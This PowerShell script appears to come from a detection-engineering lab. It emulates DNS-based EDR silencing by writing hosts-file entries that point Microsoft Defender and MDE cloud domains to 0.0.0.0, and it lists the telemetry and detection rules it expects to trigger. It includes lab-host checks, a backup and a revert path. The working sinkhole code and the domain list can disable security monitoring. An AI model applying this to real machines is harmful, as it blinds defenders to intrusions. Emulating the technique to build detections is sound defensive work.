<#
.SYNOPSIS
    KP-SILENCE-DNS: points the EDR cloud domains at 0.0.0.0 in the hosts file of a Daredevil lab
    VM.

.DESCRIPTION
    Emulates DNS-based EDR silencing (T1562.001): hosts-file entries that sinkhole the MDE and
    Defender cloud domains. The hosts file is backed up first; every added line carries a marker
    comment. The DNS cache is flushed and each domain resolved once, so the sinkhole answers
    appear in Sysmon 22 straight away. Expected telemetry: Sysmon 11 (hosts written), Sysmon 22
    answers of 0.0.0.0 (DD-013), the EDR lookups vanishing from the DNS server log (DD-013), and
    the EDR heartbeat stopping (DD-002, DD-001).

    Refuses to run when a backup from an earlier, unreverted run exists. Refuses to run anywhere
    but a marked lab host.

.PARAMETER Domain
    Domains to sinkhole. VERIFY-IN-LAB: take the names the lab sensor really uses from its DNS
    cache (Get-DnsClientCache) and pass them here.

.PARAMETER HostsPath
    The hosts file.

.PARAMETER BackupPath
    Where the original hosts file is copied for revert.ps1.

.EXAMPLE
    .\emulate.ps1 -WhatIf
#>
[CmdletBinding(SupportsShouldProcess)]
param(
    [string[]] $Domain = @(
        'winatp-gw-weu.microsoft.com',
        'winatp-gw-neu.microsoft.com',
        'eu-v20.events.data.microsoft.com',
        'wdcp.microsoft.com',
        'wdcpalt.microsoft.com'
    ),
    [string] $HostsPath = (Join-Path $env:SystemRoot 'System32\drivers\etc\hosts'),
    [string] $BackupPath = (Join-Path $env:ProgramData 'Daredevil\kingpin\KP-SILENCE-DNS.hosts')
)

Set-StrictMode -Version Latest
$ErrorActionPreference = 'Stop'
if (-not (Get-Command Assert-LabHost -ErrorAction SilentlyContinue)) {
    . (Join-Path $PSScriptRoot '..\..\tools\LabCommon.ps1')
}

function Invoke-KpSilenceDnsSinkhole {
    [CmdletBinding(SupportsShouldProcess)]
    param(
        [Parameter(Mandatory)][ValidatePattern('^[A-Za-z0-9.-]+$')][string[]] $Domain,
        [Parameter(Mandatory)][string] $HostsPath,
        [Parameter(Mandatory)][string] $BackupPath
    )
    Assert-LabHost
    $marker = '# daredevil-kingpin KP-SILENCE-DNS'
    if (Test-Path $BackupPath) {
        throw "A hosts backup from an earlier run exists ($BackupPath): run revert.ps1 first."
    }
    if (-not $PSCmdlet.ShouldProcess($HostsPath, "Sinkhole $($Domain.Count) EDR domain(s)")) { return }

    $folder = Split-Path -Parent $BackupPath
    if (-not (Test-Path $folder)) { New-Item -ItemType Directory -Path $folder -Force | Out-Null }
    Copy-Item -Path $HostsPath -Destination $BackupPath
    $lines = @($Domain | ForEach-Object { "0.0.0.0 $_ $marker" })
    Add-Content -Path $HostsPath -Value $lines -Encoding ascii
    Invoke-LabNative -FilePath 'ipconfig.exe' -ArgumentList @('/flushdns') | Out-Null
    foreach ($name in $Domain) {
        Resolve-DnsName -Name $name -ErrorAction SilentlyContinue | Out-Null
    }
    Write-LabLog "Sinkholed $($Domain.Count) domain(s) (expect Sysmon 11/22, DD-013; then DD-002/DD-001)"
    [pscustomobject]@{ Technique = 'KP-SILENCE-DNS'; Domains = $Domain; Backup = $BackupPath }
}

if ($MyInvocation.InvocationName -ne '.') {
    Invoke-KpSilenceDnsSinkhole -Domain $Domain -HostsPath $HostsPath -BackupPath $BackupPath
}
